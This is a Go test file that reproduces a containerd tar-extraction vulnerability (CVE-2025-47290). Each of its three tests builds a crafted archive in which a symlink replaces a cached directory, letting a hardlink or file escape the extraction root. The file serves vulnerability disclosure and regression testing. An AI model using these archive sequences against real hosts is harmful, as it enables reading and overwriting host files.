//go:build !windows

/*
   Copyright The containerd Authors.

   Licensed under the Apache License, Version 2.0 (the "License");
   you may not use this file except in compliance with the License.
   You may obtain a copy of the License at

       http://www.apache.org/licenses/LICENSE-2.0

   Unless required by applicable law or agreed to in writing, software
   distributed under the License is distributed on an "AS IS" BASIS,
   WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
   See the License for the specific language governing permissions and
   limitations under the License.
*/

package archive

// Reproduction for CVE-2025-47290 / GHSA-cm76-qm8v-3j95
//
// The vulnerability is a TOCTOU (time-of-check-to-time-of-use) in containerd v2.1.0
// introduced by the cachedRootPath optimization in applyNaive and hardlinkRootPath.
//
// The cachedRootPath memoizes results of fs.RootPath calls. A crafted tar archive
// can exploit this by:
//   1. Creating a directory entry (e.g. "cachedir/") — this caches "cachedir/" → root/cachedir
//   2. Replacing that directory with a symlink pointing outside root
//   3. Subsequent entries using "cachedir/" as parent hit the stale cache,
//      bypassing the symlink-aware fs.RootPath check
//
// This allows host filesystem reads via hardlinks that target files outside
// the extraction root, and file writes when the symlink target has matching
// directory structure.
//
// Fixed in containerd v2.1.1 by reverting the cachedRootPath optimization
// (commit ac00b8e61: "Revert perf(applyNaive): avoid walking the tree for each
// file in the same directory").
//
// To run:
//   go test -v -run TestCVE2025_47290 ./pkg/archive/ -count=1

import (
	"archive/tar"
	"bytes"
	"context"
	"os"
	"path/filepath"
	"testing"
	"time"

	"github.com/containerd/containerd/v2/pkg/archive/tartest"
)

// TestCVE2025_47290_HardlinkEscape demonstrates reading files outside the
// extraction root via the cached hardlinkRootPath resolution.
//
// Attack sequence in the tar stream:
//   Entry 1: Dir  "cachedir/"         → creates root/cachedir, caches "cachedir/" → root/cachedir
//   Entry 2: File "cachedir/bait"     → written via cache (populates cache entry for "cachedir/")
//   Entry 3: Symlink "cachedir" → <outside_dir>
//            → replaces directory with symlink, but cache is NOT invalidated
//   Entry 4: Hardlink Name="exfiltrated" Linkname="cachedir/target"
//            → hardlinkRootPath: c.get("cachedir/") → stale root/cachedir (now a symlink!)
//            → os.Link resolves through symlink → links to outside_dir/target
//
// Result: "exfiltrated" inside root is a hardlink to a file outside root.
func TestCVE2025_47290_HardlinkEscape(t *testing.T) {
	root := t.TempDir()
	outsideDir := t.TempDir()

	// Create a "secret" file outside root that we want to exfiltrate via hardlink
	secretContent := []byte("SECRET HOST DATA - CVE-2025-47290")
	secretPath := filepath.Join(outsideDir, "target")
	if err := os.WriteFile(secretPath, secretContent, 0644); err != nil {
		t.Fatalf("Setup: failed to create target file: %v", err)
	}

	tc := tartest.TarContext{}.WithUIDGID(os.Getuid(), os.Getgid()).WithModTime(time.Now().UTC())

	// Craft malicious tar that poisons the cache then exploits hardlinkRootPath
	w := tartest.TarAll(
		// Step 1: Create directory — populates cachedRootPath for "cachedir/"
		tc.Dir("cachedir", 0755),
		// Step 2: File in that dir — ensures "cachedir/" cache entry is set
		tc.File("cachedir/bait", []byte("bait"), 0644),
		// Step 3: Replace directory with symlink to outside dir
		// applyNaive removes the dir and creates the symlink, but does NOT
		// invalidate the cachedRootPath entry for "cachedir/"
		tc.Symlink(outsideDir, "cachedir"),
		// Step 4: Hardlink whose Linkname uses the cached (stale) "cachedir/" prefix
		// hardlinkRootPath resolves "cachedir/target" using the cache → root/cachedir/target
		// But root/cachedir is now a symlink → os.Link follows it → links to outsideDir/target
		tc.Link("cachedir/target", "exfiltrated"),
	)

	tr := tartest.TarFromWriterTo(w)
	// Apply may return an error from the dirs mtime handling (which freshly resolves
	// the now-symlinked directory), but the hardlink has already been created by then.
	Apply(context.Background(), root, tr)

	// Verify: "exfiltrated" should contain the secret content from outside root
	exfilPath := filepath.Join(root, "exfiltrated")
	data, err := os.ReadFile(exfilPath)
	if err != nil {
		if os.IsNotExist(err) {
			t.Fatal("RESULT: Vulnerability NOT reproduced — exfiltrated file not created (likely patched)")
		}
		t.Fatalf("Unexpected error reading exfiltrated file: %v", err)
	}

	if !bytes.Equal(data, secretContent) {
		t.Fatalf("Exfiltrated file has unexpected content: %q (expected %q)", data, secretContent)
	}

	// Confirm same inode (true hardlink, not a copy)
	fi1, err1 := os.Stat(secretPath)
	fi2, err2 := os.Stat(exfilPath)
	if err1 != nil || err2 != nil {
		t.Fatalf("Failed to stat files: %v / %v", err1, err2)
	}

	if !os.SameFile(fi1, fi2) {
		t.Fatal("Files have same content but different inodes — expected hardlink")
	}

	t.Log("=== CVE-2025-47290 REPRODUCED (Hardlink Escape) ===")
	t.Logf("  Extraction root: %s", root)
	t.Logf("  Outside dir:     %s", outsideDir)
	t.Logf("  Secret file:     %s", secretPath)
	t.Logf("  Exfiltrated to:  %s (same inode confirmed)", exfilPath)
	t.Logf("  Content:         %q", string(data))
	t.Log("")
	t.Log("  The stale cachedRootPath allowed hardlinkRootPath to resolve")
	t.Log("  'cachedir/target' through a symlink that replaced the original")
	t.Log("  directory, creating a hardlink to a file outside the extraction root.")
}

// TestCVE2025_47290_FileWriteEscape demonstrates writing files outside the
// extraction root when the symlink target has matching directory structure.
//
// Attack sequence:
//   Entry 1: Dir  "a/"       → caches "a/" → root/a
//   Entry 2: Dir  "a/b/"     → caches "a/b/" → root/a/b
//   Entry 3: File "a/b/orig" → uses cache, writes normally
//   Entry 4: Symlink "a" → <outside_dir> (which has a "b/" subdirectory)
//            → replaces directory, cache NOT invalidated
//   Entry 5: File "a/b/pwned"
//            → rootPath.get("a/b/") → stale root/a/b
//            → mkparent Lstats root/a/b → resolves through symlink → outside_dir/b (real dir) → passes!
//            → file written at root/a/b/pwned → resolves to outside_dir/b/pwned
//
// Result: File written to outside_dir/b/pwned — arbitrary host write.
func TestCVE2025_47290_FileWriteEscape(t *testing.T) {
	root := t.TempDir()
	outsideDir := t.TempDir()

	// Create directory structure at symlink target so mkparent's Lstat passes
	if err := os.MkdirAll(filepath.Join(outsideDir, "b"), 0755); err != nil {
		t.Fatalf("Setup: %v", err)
	}

	tc := tartest.TarContext{}.WithUIDGID(os.Getuid(), os.Getgid()).WithModTime(time.Now().UTC())

	w := tartest.TarAll(
		// Populate cache for "a/" and "a/b/"
		tc.Dir("a", 0755),
		tc.Dir("a/b", 0755),
		tc.File("a/b/orig", []byte("original"), 0644),
		// Replace "a" with symlink — cache entries for "a/" and "a/b/" become stale
		tc.Symlink(outsideDir, "a"),
		// File write using stale "a/b/" cache entry
		// mkparent checks root/a/b → resolves through symlink → outsideDir/b (exists, is dir) → OK
		// File lands at outsideDir/b/pwned
		tc.File("a/b/pwned", []byte("HOST_WRITE_CVE_2025_47290"), 0644),
	)

	tr := tartest.TarFromWriterTo(w)
	// Apply may error on dirs mtime handling; the file write has already occurred
	Apply(context.Background(), root, tr)

	// Check if file escaped to outside directory
	escapedPath := filepath.Join(outsideDir, "b", "pwned")
	data, err := os.ReadFile(escapedPath)
	if err != nil {
		if os.IsNotExist(err) {
			t.Fatal("RESULT: Vulnerability NOT reproduced (file write) — file not escaped (likely patched)")
		}
		t.Fatalf("Unexpected error: %v", err)
	}

	if string(data) != "HOST_WRITE_CVE_2025_47290" {
		t.Fatalf("Escaped file has unexpected content: %q", data)
	}

	t.Log("=== CVE-2025-47290 REPRODUCED (File Write Escape) ===")
	t.Logf("  Extraction root: %s", root)
	t.Logf("  Outside dir:     %s", outsideDir)
	t.Logf("  Escaped file:    %s", escapedPath)
	t.Logf("  Content:         %q", string(data))
	t.Log("")
	t.Log("  The stale cachedRootPath allowed a file write through a symlink")
	t.Log("  that replaced the original directory. mkparent passed because")
	t.Log("  Lstat followed intermediate symlinks to find the matching dir structure.")
}

// TestCVE2025_47290_Minimal is a minimal self-contained reproduction using
// raw tar headers for maximum clarity, demonstrating the hardlink variant.
//
// Run: go test -v -run TestCVE2025_47290_Minimal ./pkg/archive/
func TestCVE2025_47290_Minimal(t *testing.T) {
	root := t.TempDir()
	outsideDir := t.TempDir()

	// The file we'll exfiltrate via hardlink
	targetContent := []byte("sensitive_host_file_content")
	targetPath := filepath.Join(outsideDir, "sensitive")
	if err := os.WriteFile(targetPath, targetContent, 0644); err != nil {
		t.Fatal(err)
	}

	uid := os.Getuid()
	gid := os.Getgid()
	now := time.Now()

	// Build tar archive by hand for clarity
	var buf bytes.Buffer
	tw := tar.NewWriter(&buf)

	// 1. Directory entry — seeds the cachedRootPath cache for "d/"
	tw.WriteHeader(&tar.Header{
		Typeflag: tar.TypeDir,
		Name:     "d/",
		Mode:     0755,
		Uid:      uid, Gid: gid,
		ModTime: now,
	})

	// 2. File in directory — uses "d/" cache entry (confirms it's populated)
	bait := []byte("x")
	tw.WriteHeader(&tar.Header{
		Typeflag: tar.TypeReg,
		Name:     "d/file",
		Mode:     0644,
		Size:     int64(len(bait)),
		Uid:      uid, Gid: gid,
		ModTime: now,
	})
	tw.Write(bait)

	// 3. Replace "d" with a symlink pointing outside root
	// The cached entry for "d/" is NOT invalidated
	tw.WriteHeader(&tar.Header{
		Typeflag: tar.TypeSymlink,
		Name:     "d",
		Linkname: outsideDir,
		Mode:     0777,
		Uid:      uid, Gid: gid,
		ModTime: now,
	})

	// 4. Hardlink: linkname "d/sensitive" exploits the stale cache
	//    hardlinkRootPath calls c.get("d/") which returns cached root/d
	//    os.Link resolves root/d/sensitive → follows symlink → outsideDir/sensitive
	tw.WriteHeader(&tar.Header{
		Typeflag: tar.TypeLink,
		Name:     "stolen",
		Linkname: "d/sensitive",
		Mode:     0644,
		Uid:      uid, Gid: gid,
		ModTime: now,
	})

	tw.Close()

	// Apply the malicious tar — may error at dirs mtime step (after hardlink is created)
	Apply(context.Background(), root, &buf)

	// Verify: "stolen" should be a hardlink to the outside file
	stolenPath := filepath.Join(root, "stolen")
	data, err := os.ReadFile(stolenPath)
	if err != nil {
		if os.IsNotExist(err) {
			t.Fatal("NOT REPRODUCED: hardlink not created (patched?)")
		}
		t.Fatalf("Error reading stolen file: %v", err)
	}

	if !bytes.Equal(data, targetContent) {
		t.Fatalf("Content mismatch: got %q, want %q", data, targetContent)
	}

	// Confirm same inode
	s1, _ := os.Stat(targetPath)
	s2, _ := os.Stat(stolenPath)
	if !os.SameFile(s1, s2) {
		t.Fatal("Not same file (different inodes)")
	}

	t.Log("=== CVE-2025-47290 REPRODUCED ===")
	t.Logf("Hardlink at %s points to %s (outside extraction root)", stolenPath, targetPath)
	t.Logf("Content: %q", string(data))
	t.Log("")
	t.Log("Root cause: cachedRootPath in hardlinkRootPath returned a stale cached")
	t.Log("resolution for 'd/' after the directory was replaced by a symlink.")
	t.Log("os.Link then followed the symlink to create a hardlink to a file")
	t.Log("outside the extraction root — enabling host filesystem reads.")
}
